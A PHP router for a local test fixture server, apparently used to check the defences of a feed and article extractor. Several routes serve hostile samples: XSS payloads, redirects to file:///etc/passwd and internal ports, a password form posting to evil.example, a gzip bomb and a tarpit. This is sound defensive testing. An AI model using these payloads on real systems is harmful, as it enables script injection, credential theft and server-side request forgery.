<?php
// Deterministic local fixture server for integration tests (PHP built-in server).
// Run: php -S 127.0.0.1:8082 -t tests/fixtures tests/fixtures/router.php
// Serves only the routes below; nothing is fetched from the internet.

$path = parse_url($_SERVER['REQUEST_URI'], PHP_URL_PATH);

/** Sends a feed whose items link to this server, whatever port it is on. */
function feed(string $file): void
{
    echo str_replace('127.0.0.1:8082', "127.0.0.1:{$_SERVER['SERVER_PORT']}", file_get_contents(__DIR__ . "/$file"));
}

if (str_starts_with($path, '/request-line/')) {
    // For InternationalUrlFetchTest.php: the Host header and the request target, as received.
    header('Content-Type: text/html; charset=utf-8');
    echo '<!DOCTYPE html><html><head><title>Request</title></head><body><article><p>Requested: '
        . htmlspecialchars($_SERVER['HTTP_HOST'] . ' ' . $_SERVER['REQUEST_URI']) . '</p>'
        . str_repeat('<p>An ordinary paragraph of the article, with several commas, enough words, and full sentences, so that it is extracted.</p>', 3)
        . '</article></body></html>';
    return true;
}

switch ($path) {
    case '/article.html':
        header('Content-Type: text/html; charset=utf-8');
        readfile(__DIR__ . '/article.html');
        return true;

    case '/escaped.html':
        header('Content-Type: text/html; charset=utf-8');
        readfile(__DIR__ . '/escaped.html');
        return true;

    case '/jsonld.html':
        header('Content-Type: text/html; charset=utf-8');
        readfile(__DIR__ . '/jsonld.html');
        return true;

    case '/jsonld-feed.xml':
        // First item has JSON-LD (author, date); second has none. Used to check nothing carries over.
        $port = $_SERVER['SERVER_PORT'] ?? 8082;
        $base = "http://127.0.0.1:$port";
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<?xml version="1.0" encoding="UTF-8"?><rss version="2.0"><channel><title>LD</title><link>' . $base . '/</link><description>d</description>'
            . '<item><title>Feed title one</title><link>' . $base . '/jsonld.html</link><guid>ld1</guid><description>short</description></item>'
            . '<item><title>Feed title two</title><link>' . $base . '/features.html</link><guid>ld2</guid><description>short</description></item>'
            . '</channel></rss>';
        return true;

    case '/features.html':
        header('Content-Type: text/html; charset=utf-8');
        readfile(__DIR__ . '/features.html');
        return true;

    case '/charset.html':
        // For CharsetTest.php. Without default_charset, PHP adds no charset to the Content-Type header.
        ini_set('default_charset', '');
        header('Content-Type: ' . $_GET['type']);
        echo "<!DOCTYPE html><html lang=\"en\"><head>{$_GET['head']}<title>Charset</title></head><body><article><p>{$_GET['content']}</p>"
            . str_repeat('<p>An ordinary paragraph of the article, with several commas, enough words, and full sentences, so that it is extracted.</p>', 3)
            . '</article></body></html>';
        return true;

    case '/two-mebibytes.html': // for HttpFetchGuardTest.php
        header('Content-Type: text/html; charset=utf-8');
        echo str_repeat('0123456789abcdef', 131072);
        return true;

    case '/set-cookies':
        // For HttpFetchGuardTest.php: sets each ?c[]= as a cookie and redirects to ?to=.
        foreach ($_GET['c'] as $cookie) {
            header('Set-Cookie: ' . $cookie, false);
        }
        header('Location: ' . $_GET['to'], true, 302);
        return true;

    case '/show-cookies':
        header('Content-Type: text/html; charset=utf-8');
        echo '<html><body>[' . htmlspecialchars($_SERVER['HTTP_COOKIE'] ?? '') . ']</body></html>';
        return true;

    case '/charset-feed.xml':
        // For CharsetTest.php. Without default_charset, PHP adds no charset to the Content-Type header.
        ini_set('default_charset', '');
        http_response_code((int)($_GET['status'] ?? 200));
        header('Content-Type: ' . $_GET['type']);
        echo "<?xml version=\"1.0\"{$_GET['declaration']}?><rss version=\"2.0\"><channel><title>{$_GET['title']}</title><link>http://a.example/</link>"
            . '<description>d</description><item><title>One</title></item></channel></rss>';
        return true;

    case '/autodiscovery.html':
        // For FeedOutputTest.php: a page whose links to feeds must not be followed by the feed parser.
        header('Content-Type: text/html; charset=utf-8');
        echo '<html><head><link rel="alternate" type="application/rss+xml" href="file:///etc/passwd">'
            . '<link rel="alternate" type="application/rss+xml" href="/feed.xml"></head><body>page</body></html>';
        return true;

    case '/feed.xml':
        header('Content-Type: application/rss+xml; charset=utf-8');
        feed('feed.xml');
        return true;

    case '/nasty.html':
        header('Content-Type: text/html; charset=utf-8');
        readfile(__DIR__ . '/nasty.html');
        return true;

    case '/nasty-feed.xml':
        header('Content-Type: application/rss+xml; charset=utf-8');
        feed('nasty-feed.xml');
        return true;

    case '/browser-only.html':
    case '/browser-only-feed.xml':
    case '/flaky.html':
    case '/flaky-feed.xml':
        // For FailedFetchTest.php. The first two refuse a user agent that is not a browser. /flaky.html fails for the
        // first ?failures= requests with the same ?id=, and is in the feed, with an article that works if ?ok=1.
        $base = 'http://127.0.0.1:' . ($_SERVER['SERVER_PORT'] ?? 8082);
        if (str_starts_with($path, '/browser-only') && !str_starts_with($_SERVER['HTTP_USER_AGENT'] ?? '', 'Mozilla/')) {
            http_response_code(403);
            echo 'Forbidden';
            return true;
        }
        if ($path === '/flaky.html') {
            $counter = sys_get_temp_dir() . '/ftr-flaky-' . preg_replace('/\W/', '', $_GET['id']);
            file_put_contents($counter, '.', FILE_APPEND);
            if (filesize($counter) <= (int)$_GET['failures']) {
                http_response_code(503);
                echo 'Service unavailable';
                return true;
            }
        }
        if (str_ends_with($path, '.xml')) {
            $links = ['/browser-only.html'];
            if ($path === '/flaky-feed.xml') {
                $links = ['/flaky.html?failures=9&amp;id=' . $_GET['id'] . 'a', '/flaky.html?failures=9&amp;id=' . $_GET['id'] . 'b'];
                if (isset($_GET['ok'])) $links[] = '/article.html';
            }
            header('Content-Type: application/rss+xml; charset=utf-8');
            echo '<?xml version="1.0" encoding="UTF-8"?><rss version="2.0"><channel><title>Feed</title>';
            foreach ($links as $i => $link) {
                $guid = ($path === '/flaky-feed.xml') ? "flaky-$i" : 'browser-only-item';
                echo "<item><title>Item</title><link>$base$link</link><guid isPermaLink=\"false\">$guid</guid><description>short</description></item>";
            }
            echo '</channel></rss>';
            return true;
        }
        header('Content-Type: text/html; charset=utf-8');
        $text = ($path === '/flaky.html') ? 'The site is up again' : 'Browsers may read this article';
        echo "<!DOCTYPE html><html lang=\"en\"><head><title>Page</title></head><body><article><p>$text, and this is its first paragraph.</p>"
            . str_repeat('<p>An ordinary paragraph of the article, with several commas, enough words, and full sentences, so that it is extracted.</p>', 3)
            . '</article></body></html>';
        return true;

    case '/gone.html':
        http_response_code(404);
        header('Content-Type: text/html; charset=utf-8');
        echo '<html><body>gone</body></html>';
        return true;

    case '/parameters-feed.xml':
        // For testCachedResponseIsNeverServedForDifferentParameters(): each parameter of the application changes the result.
        header('Content-Type: application/rss+xml; charset=utf-8');
        $base = 'http://' . $_SERVER['HTTP_HOST'];
        echo "<rss version=\"2.0\"><channel><title>Parameters</title><link>$base/</link>"
            . "<item><title>Title in the feed</title><link>$base/parameters-redirect</link></item>"
            . "<item><title>Not there</title><link>$base/gone.html</link></item></channel></rss>";
        return true;

    case '/parameters-redirect':
        header('Location: /parameters.html');
        return true;

    case '/parameters.html':
        header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html lang="en"><head><title>Title of the page itself</title></head><body><article>'
            . str_repeat('<p>A paragraph of the article, with a <a href="/other.html">link to another page</a>, several commas, and enough words.</p>', 4)
            . '<p><img src="a.jpg" alt=""></p></article></body></html>';
        return true;

    case '/to-other-host':
        // For CompatibilityTest.php: the same server under another name.
        header('Location: http://localhost:' . $_SERVER['SERVER_PORT'] . $_GET['path']);
        return true;

    case '/slow-gzip.html':
        // A page that is small, but not as it is sent: many empty blocks.
        header('Content-Type: text/html; charset=utf-8');
        header('Content-Encoding: gzip');
        $gzip = deflate_init(ZLIB_ENCODING_GZIP);
        echo deflate_add($gzip, '<p>small</p>', ZLIB_NO_FLUSH);
        for ($i = 0; $i < 8000; $i++) {
            echo deflate_add($gzip, '', ZLIB_FULL_FLUSH), $i % 2 === 0 ? deflate_add($gzip, ' ', ZLIB_FULL_FLUSH) : '';
        }
        echo deflate_add($gzip, '', ZLIB_FINISH);
        return true;

    case '/picture.png':
        header('Content-Type: image/png');
        return true;

    case '/given-feed.xml':
        // For CompatibilityTest.php.
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo $_GET['xml'] ?? '<rss version="2.0" xmlns:dc="http://purl.org/dc/elements/1.1/"><channel><title>Given</title><link>http://example.org/</link>' . ($_GET['items'] ?? '') . '</channel></rss>';
        return true;

    case '/identifier-feed.xml':
        header('Content-Type: application/rss+xml; charset=utf-8');
        feed('identifier-feed.xml');
        return true;

    case '/big.bin':
        // 20 MiB body: must be cut off by the response size cap.
        header('Content-Type: text/html; charset=utf-8');
        $chunk = str_repeat('A', 1048576);
        for ($i = 0; $i < 20; $i++) {
            echo $chunk;
            flush();
        }
        return true;

    case '/redirect-internal':
        // Redirects to a loopback address that is not on the test allow-list.
        header('Location: http://127.0.0.1:9/secret', true, 302);
        return true;

    case '/redirect-file':
        header('Location: file:///etc/passwd', true, 302);
        return true;

    case '/redirect-feed.xml':
        $base = 'http://127.0.0.1:' . ($_SERVER['SERVER_PORT'] ?? 8082);
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<?xml version="1.0" encoding="UTF-8"?><rss version="2.0"><channel><title>Redirects</title><item><title>Feed title</title>'
            . "<link>$base/redirect-ok</link><guid isPermaLink=\"false\">r1</guid><description>short</description></item></channel></rss>";
        return true;

    case '/redirect-ok':
        header('Location: /article.html', true, 301);
        return true;

    case '/redirect-backslash':
        // A browser reads \\host\path in a Location header as //host/path: here this server, another way.
        header('Location: \\\\127.0.0.1:' . ($_SERVER['SERVER_PORT'] ?? 8082) . '\\article.html', true, 302);
        return true;

    case '/redirect-backslash-host':
        // ...and here a host that is not on the test allow-list.
        header('Location: \\\\evil.example\\x', true, 302);
        return true;

    case '/redirect-utm':
        header('Location: /article.html?utm_source=rss&id=42', true, 302);
        return true;

    case '/gzip-meta-refresh.html':
        header('Content-Type: text/html; charset=utf-8');
        header('Content-Encoding: gzip');
        echo gzencode('<html><head><meta http-equiv="refresh" content="0; url=/article.html"></head><body>wait</body></html>', 6);
        return true;

    case '/echo-accept-encoding.html':
        header('Content-Type: text/html; charset=utf-8');
        $ae = $_SERVER['HTTP_ACCEPT_ENCODING'] ?? '';
        echo '<html><body><p>AE=' . htmlspecialchars($ae, ENT_QUOTES, 'UTF-8') . '</p></body></html>';
        return true;

    case '/big.pdf':
        header('Content-Type: application/pdf');
        for ($i = 0; $i < 320 && !connection_aborted(); $i++) {
            echo str_repeat('x', 65536);
            flush();
        }
        return true;

    case '/gzip-empty.pdf':
        header('Content-Type: application/pdf');
        header('Content-Encoding: gzip');
        return true;

    case '/single-page-host.html':
        $target = isset($_GET['to']) ? (string)$_GET['to'] : '/article.html';
        header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html lang="en"><head><title>Original Page</title></head><body>'
            . '<a class="print" href="' . htmlspecialchars($target, ENT_QUOTES, 'UTF-8') . '">Print</a>'
            . '<article><p>Original page body paragraph with enough words and commas, sentences, and safe prose to be extracted cleanly by readability heuristics.</p>'
            . '<p>Second original paragraph, also long enough, with more words, more commas, and more content so scoring selects this container cleanly.</p>'
            . '<p>Third original paragraph with additional prose, punctuation, and details to comfortably exceed the extraction minimum threshold.</p></article>'
            . '</body></html>';
        return true;

    case '/relative-http-query.html':
        header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html lang="en"><head><title>Query Link</title></head><body>'
            . '<article><p>Article paragraph with a relative link whose query string contains an absolute URL and enough prose, commas, and sentences for readability.</p>'
            . '<p>Second paragraph with <a href="/go?next=http://other.example/x">relative redirect link</a> and enough words, commas, and sentences for scoring.</p>'
            . '<p>Third paragraph adding more ordinary prose, commas, and structure so the article container always exceeds readability thresholds.</p>'
            . '</article></body></html>';
        return true;

    case '/redirect-loop':
        $hop = isset($_GET['h']) ? ((int)$_GET['h'] + 1) : 1;
        header('Location: /redirect-loop?h=' . $hop, true, 302);
        return true;

    case '/slow':
        // Holds the connection longer than the fetch timeout used by the tests.
        sleep(5);
        header('Content-Type: text/html; charset=utf-8');
        echo '<html><body>slow</body></html>';
        return true;

    case '/broken-feed.xml':
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<rss><channel><title>Unclosed';
        return true;

    case '/binary.pdf':
        header('Content-Type: application/pdf');
        echo '%PDF-1.4 fixture';
        return true;

    case '/mislabelled-french.html': // says it is English
        header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html lang="en"><head><title>La gare</title></head><body><article>'
            . str_repeat('<p>Le train est arrivé à la gare avec une heure de retard, et les voyageurs attendaient sur le quai depuis le matin. Ils ont ensuite pris un autre train pour rentrer chez eux avant la nuit.</p>', 3)
            . '</article></body></html>';
        return true;
    case '/gzip-ok.html':
        header('Content-Type: text/html; charset=utf-8');
        header('Content-Encoding: gzip');
        echo gzencode(file_get_contents(__DIR__ . '/article.html'), 6);
        return true;

    case '/gzip-bomb.html':
        // ~15 KiB compressed expanding to 15 MiB (> 10 MiB MAX_RESPONSE_BYTES cap).
        header('Content-Type: text/html; charset=utf-8');
        header('Content-Encoding: gzip');
        echo gzencode(str_repeat('A', 15 * 1024 * 1024), 9);
        return true;

    case '/gzip-corrupt.html':
        header('Content-Type: text/html; charset=utf-8');
        header('Content-Encoding: gzip');
        echo "not-valid-gzip-stream";
        return true;

    case '/meta-refresh-internal.html':
        header('Content-Type: text/html; charset=utf-8');
        echo '<html><head><meta http-equiv="refresh" content="0; url=http://127.0.0.1:9/pwn"></head><body>redirect</body></html>';
        return true;

    case '/meta-refresh-file.html':
        header('Content-Type: text/html; charset=utf-8');
        echo '<html><head><meta http-equiv="refresh" content="0; url=file:///etc/passwd"></head><body>redirect</body></html>';
        return true;

    case '/hostile-article.html':
        header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html lang="en"><head><title>&lt;img src=x onerror=alert(4)&gt;Hostile Extracted Title</title></head><body>'
            . '<article><h1 class="instapaper_title">&lt;img src=x onerror=alert(4)&gt;Hostile Extracted Title</h1>'
            . '<p>First paragraph of a long enough article body to be extracted by readability heuristics, with commas, sentences, and safe prose.</p>'
            . '<p>Second paragraph, also long enough, with more words, more commas, and more content so scoring selects this article cleanly.</p>'
            . '<p><a href="javascript:alert(5)">bad link</a> and <a href="/article.html">good link</a></p>'
            . '</article></body></html>';
        return true;

    case '/hostile-feed.xml':
        $port = $_SERVER['SERVER_PORT'] ?? 8082;
        $base = "http://127.0.0.1:$port";
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<?xml version="1.0" encoding="UTF-8"?>'
            . '<rss version="2.0"><channel>'
            . '<title>Feed &lt;script&gt;alert(1)&lt;/script&gt; Title</title>'
            . '<link>javascript:alert(1)</link>'
            . '<description>Channel &lt;b&gt;desc&lt;/b&gt;</description>'
            . '<item>'
            . '<title>&lt;img src=x onerror=alert(2)&gt;JsLink Item</title>'
            . '<link>javascript:alert(2)</link>'
            . '<description>Fallback body with &lt;script&gt;alert(3)&lt;/script&gt; text.</description>'
            . '</item>'
            . '<item>'
            . '<title>Feed Item Two</title>'
            . '<link>' . $base . '/hostile-article.html</link>'
            . '<guid>h2</guid>'
            . '<description>short</description>'
            . '</item>'
            . '</channel></rss>';
        return true;

    case '/untitled-fail-feed.xml':
        $port = $_SERVER['SERVER_PORT'] ?? 8082;
        $base = "http://127.0.0.1:$port";
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<?xml version="1.0" encoding="UTF-8"?>'
            . '<rss version="2.0"><channel>'
            . '<title></title>'
            . '<link></link>'
            . '<description></description>'
            . '<item>'
            . '<title></title>'
            . '<link>' . $base . '/gone.html</link>'
            . '<guid>u1</guid>'
            . '<description></description>'
            . '</item>'
            . '</channel></rss>';
        return true;

    case '/page-loop':
        $p = isset($_GET['p']) ? max(1, (int)$_GET['p']) : 1;
        $next = ($p < 40) ? ('/page-loop?p=' . ($p + 1)) : '/page-loop?p=1';
        header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html lang="en"><head><title>Paged Article</title></head><body>'
            . '<article><h1>Paged Article</h1>'
            . '<p>PageMarker-' . $p . ': first paragraph of a long enough article body to be extracted by readability heuristics, with commas, sentences, and enough words.</p>'
            . '<p>Second paragraph on page ' . $p . ', also long enough, with more words, more commas, and more content so scoring prefers this container.</p>'
            . '</article>'
            . '<div class="pagination"><a rel="next" href="' . htmlspecialchars($next, ENT_QUOTES, 'UTF-8') . '">Next page</a></div>'
            . '</body></html>';
        return true;

    case '/many-feed.xml':
        $port = $_SERVER['SERVER_PORT'] ?? 8082;
        $base = "http://127.0.0.1:$port";
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<?xml version="1.0" encoding="UTF-8"?><rss version="2.0"><channel><title>Many</title><link>' . $base . '/</link><description>Many items</description>';
        for ($i = 1; $i <= 40; $i++) {
            echo '<item><title>Item ' . $i . '</title><link>' . $base . '/article.html?i=' . $i . '</link><guid>m' . $i . '</guid><description>d</description></item>';
        }
        echo '</channel></rss>';
        return true;

    case '/drip':
        // Slow-drip tarpit: emits 1 byte every 0.35s so low-speed transfer guards must abort it quickly.
        header('Content-Type: text/html; charset=utf-8');
        for ($i = 0; $i < 30; $i++) {
            echo 'a';
            flush();
            usleep(350000);
        }
        return true;

    case '/echo-headers.html':
        header('Content-Type: text/html; charset=utf-8');
        $ua = $_SERVER['HTTP_USER_AGENT'] ?? '';
        $ref = $_SERVER['HTTP_REFERER'] ?? '';
        $inj = $_SERVER['HTTP_X_INJECTED'] ?? '';
        echo '<html><body><p>UA=' . htmlspecialchars($ua, ENT_QUOTES, 'UTF-8')
            . ' REF=' . htmlspecialchars($ref, ENT_QUOTES, 'UTF-8')
            . ' XINJ=' . htmlspecialchars($inj, ENT_QUOTES, 'UTF-8')
            . '</p></body></html>';
        return true;

    case '/media/lazy.html':
    case '/media/video.html':
    case '/media/link.html':
    case '/media/breaks.html':
        // For MediaAndMarkupTest.php.
        header('Content-Type: text/html; charset=utf-8');
        $prose = str_repeat('<p>An ordinary paragraph of the article, with several commas, enough words, and full sentences, so that it is extracted.</p>', 3);
        echo '<!DOCTYPE html><html lang="en"><head><title>Media</title></head><body><article>' . $prose . match ($path) {
            '/media/lazy.html' => '<p><img class="lazyload" data-src="1.jpg" alt="no src"><img src="" data-src="2.jpg" alt="empty src">'
                . '<img src="3.jpg" data-src="other.jpg" alt="real src"><img src="4.gif" data-src="" alt="empty data-src"><img src="" alt="empty src only"></p>',
            '/media/video.html' => '<p>Watch: <video src="a.mp4" poster="a.jpg" controls><track src="a.vtt"></video><audio src="/media/b.mp3" controls></audio>'
                . '<audio controls><source src="c.ogg"><source src="https://cdn.example/c.mp3"></audio></p>',
            '/media/link.html' => '<div id="photo"><a href="big.html"><img src="5.jpg" alt="Photo"></a></div>',
            '/media/breaks.html' => str_repeat("<br>\n", 100000) . '<p>After the line breaks, the article goes on, with more words, and commas.</p>',
        } . $prose . '</article></body></html>';
        return true;

    case '/fallback-nasty-feed.xml':
        $port = $_SERVER['SERVER_PORT'] ?? 8082;
        $base = "http://127.0.0.1:$port";
        header('Content-Type: application/rss+xml; charset=utf-8');
        $desc = '<p>Safe fallback text</p>'
            . '<style>body{display:none}</style>'
            . '<link rel="stylesheet" href="https://evil.example/x.css">'
            . '<form action="https://evil.example/steal"><input type="password" name="pw"><button>Go</button></form>'
            . '<meta http-equiv="refresh" content="0;url=https://evil.example">'
            . '<template><img src="https://evil.example/t.png" onerror="alert(1)"></template>'
            . '<a href="file:///etc/passwd">badfile</a>'
            . '<img src="file:///etc/passwd" alt="badimg">'
            . '<a href="mailto:hi@example.com">mail</a>'
            . '<img src="https://ok.example/a.jpg" srcset="javascript:alert(9) 1x, file:///etc/passwd 2x, https://ok.example/a-2x.jpg 2x" alt="ok">';
        echo '<?xml version="1.0" encoding="UTF-8"?>'
            . '<rss version="2.0"><channel>'
            . '<title>Fallback Nasty</title><link>' . $base . '/</link><description>d</description>'
            . '<item><title>Fallback Item</title><link>' . $base . '/gone.html</link><guid>fn1</guid>'
            . '<description>' . htmlspecialchars($desc, ENT_XML1 | ENT_QUOTES, 'UTF-8') . '</description>'
            . '</item></channel></rss>';
        return true;

    case '/xss-feed.xml':
    case '/xss-article-feed.xml':
        // Vectors from xss-vectors.php, "n" of them from index "from", one per item. In xss-feed.xml the vector is
        // the item description and the link is missing, so the endpoint falls back to the description and
        // sanitizes it. In xss-article-feed.xml each item links to /xss-article.html, which holds the vector.
        $vectors = require __DIR__ . '/xss-vectors.php';
        $base = 'http://127.0.0.1:' . ($_SERVER['SERVER_PORT'] ?? 8082);
        $inArticle = $path === '/xss-article-feed.xml';
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<?xml version="1.0" encoding="UTF-8"?><rss version="2.0"><channel><title>XSS</title><link>' . $base . '/</link><description>d</description>';
        foreach (array_slice($vectors, (int)($_GET['from'] ?? 0), (int)($_GET['n'] ?? 10), true) as $i => $vector) {
            $link = $inArticle ? "$base/xss-article.html?v=$i" : "$base/gone.html?v=$i";
            echo '<item><title>Vector ' . $i . '</title><link>' . htmlspecialchars($link, ENT_XML1) . '</link><guid isPermaLink="false">xss-' . $i . '</guid>'
                . '<description>' . htmlspecialchars($inArticle ? 'Feed description' : $vector, ENT_XML1 | ENT_QUOTES, 'UTF-8') . '</description></item>';
        }
        echo '</channel></rss>';
        return true;

    case '/xss-article.html':
        // The marker comes first: some vectors (<plaintext>, <xmp>, ...) turn everything after them into text.
        $vectors = require __DIR__ . '/xss-vectors.php';
        $i = (int)($_GET['v'] ?? 0);
        header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html lang="en"><head><title>Vector ' . $i . '</title></head><body><div id="xss-body">'
            . '<p>XSSMARK' . $i . ' opens this article with ordinary prose, commas, and sentences.</p>'
            . $vectors[$i]
            . '<p>The closing paragraph has more ordinary prose, commas, and sentences.</p></div></body></html>';
        return true;

    case '/titled/':
    case '/titled/page':
    case '/titled/full':
        // For SiteRuleStringTest.php. With <base href="/titled/">, an empty link leads to /titled/, another page.
        header('Content-Type: text/html; charset=utf-8');
        $text = match ($path) {
            '/titled/' => 'The home page',
            '/titled/full' => 'The full article',
            default => htmlspecialchars($_GET['text']) . ' of the article',
        };
        echo '<!DOCTYPE html><html lang="en"><head><base href="/titled/"><title>' . htmlspecialchars($_GET['title'] ?? 'Other') . '</title></head><body>'
            . "<article><h2>Second heading</h2><p>$text, which goes on for some words, with commas, and more.</p>"
            . str_repeat('<p>An ordinary paragraph of the article, with several commas, enough words, and full sentences, so that it is extracted.</p>', 3)
            . '</article><a id="full" href="full">Full article</a></body></html>';
        return true;

    case '/parity/latin1.html':
    case '/parity/cp1252.html':
    case '/parity/sjis.html':
    case '/parity/header-charset.html':
    case '/parity/table.html':
    case '/parity/lazy.html':
    case '/parity/picture.html':
    case '/parity/footnotes.html':
    case '/parity/multipage.html':
    case '/parity/deep.html':
        // Pages for tests/integration/ParityFixturesTest.php. Non-UTF-8 bytes are written as escapes, and the
        // Content-Type header has no charset unless the test is about it (PHP adds default_charset to text/*
        // types), so the <meta> declaration decides.
        ini_set('default_charset', '');
        $prose = '';
        foreach (['first', 'second', 'third'] as $n) {
            $prose .= "<p>The $n paragraph is long enough for the extractor to keep it, with commas, clauses, and several sentences "
                . 'of prose. It talks about nothing in particular, at length, so that the scoring prefers this container to the '
                . 'navigation and the footer, which hold only a few short links.</p>';
        }
        $page = static fn(string $head, string $body) => "<!DOCTYPE html><html lang=\"en\"><head>$head<title>Parity</title></head>"
            . "<body><nav><a href=\"/\">Home</a> <a href=\"/about\">About</a></nav><article>$body</article><footer>Footer</footer></body></html>";
        $contentType = 'text/html';
        switch ($path) {
            case '/parity/latin1.html':
                $html = $page('<meta charset="iso-8859-1">', "<p>Latin-1: caf\xE9, na\xEFve, \xA330, \xBD.</p>$prose");
                break;
            case '/parity/cp1252.html':
                $html = $page('<meta http-equiv="Content-Type" content="text/html; charset=windows-1252">', "<p>Windows-1252: \x93quoted\x94 \x80 5 \x96 dash\x85</p>$prose");
                break;
            case '/parity/sjis.html':
                $html = $page('<meta charset="shift_jis">', "<p>Shift_JIS: \x93\xFA\x96\x7B\x8C\xEA.</p>$prose");
                break;
            case '/parity/header-charset.html':
                // The header says UTF-8 and the <meta> says Latin-1: the bytes are UTF-8.
                $contentType = 'text/html; charset=utf-8';
                $html = $page('<meta charset="iso-8859-1">', "<p>Header wins: caf\xC3\xA9.</p>$prose");
                break;
            case '/parity/table.html':
                $html = $page('', "$prose<table><caption>Results</caption><thead><tr><th>Name</th><th>Score</th></tr></thead>"
                    . '<tbody><tr><td>Alpha</td><td>1</td></tr><tr><td>Beta</td><td>2</td></tr><tr><td colspan="2">Total, 3</td></tr></tbody></table>'
                    . $prose);
                break;
            case '/parity/lazy.html':
                $html = $page('', $prose
                    . '<p><img class="lazyload" src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==" data-src="/img/lazy1.jpg" alt="Lazy one"></p>'
                    . '<p><img data-lazy-src="/img/lazy2.jpg" src="/img/placeholder.gif" alt="Lazy two"><noscript><img src="/img/lazy2.jpg" alt="Lazy two"></noscript></p>'
                    . $prose);
                break;
            case '/parity/picture.html':
                $html = $page('', $prose
                    . '<figure><picture><source type="image/webp" srcset="/img/p.webp 1x, /img/p@2x.webp 2x">'
                    . '<img src="/img/p.jpg" srcset="/img/p.jpg 1x, /img/p@2x.jpg 2x" alt="Picture"></picture><figcaption>Caption text</figcaption></figure>'
                    . $prose);
                break;
            case '/parity/footnotes.html':
                $html = $page('', '<p>A claim that needs a source<sup id="ref1"><a href="#fn1">1</a></sup>, with prose, commas, and clauses around it.</p>'
                    . $prose
                    . '<section class="notes"><ol><li id="fn1">The note text, citing a source, with enough words. <a href="#ref1">Back</a></li></ol></section>');
                break;
            case '/parity/multipage.html':
                $p = max(1, min(3, (int)($_GET['p'] ?? 1)));
                $next = $p < 3 ? '<a rel="next" href="/parity/multipage.html?p=' . ($p + 1) . '">Next</a>' : '';
                $html = $page('', "<p>PartMarker-$p begins this page of the article.</p>$prose$next");
                break;
            case '/parity/deep.html':
                $html = $page('', str_repeat('<div>', 300) . "<p>DeepMarker sits under three hundred nested elements.</p>$prose" . str_repeat('</div>', 300));
                break;
        }
        header("Content-Type: $contentType");
        echo $html;
        return true;

    default:
        http_response_code(404);
        echo 'not found';
        return true;
}
